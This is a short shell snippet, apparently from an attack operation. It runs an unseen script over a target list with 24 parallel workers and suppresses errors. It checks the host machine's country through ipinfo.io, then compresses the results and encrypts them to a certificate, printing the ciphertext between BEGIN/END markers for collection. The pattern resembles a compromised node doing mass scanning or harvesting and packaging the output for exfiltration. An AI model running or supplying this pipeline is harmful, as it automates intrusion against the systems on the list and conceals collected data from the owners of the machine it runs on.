xargs -P 24 -n 1 bash one.sh < list.txt > out.txt 2>/dev/null
wc -l < out.txt; curl -s https://ipinfo.io/country
echo BEGIN; gzip -9c out.txt | openssl smime -encrypt -binary -aes-256-cbc -outform PEM c.pem; echo END
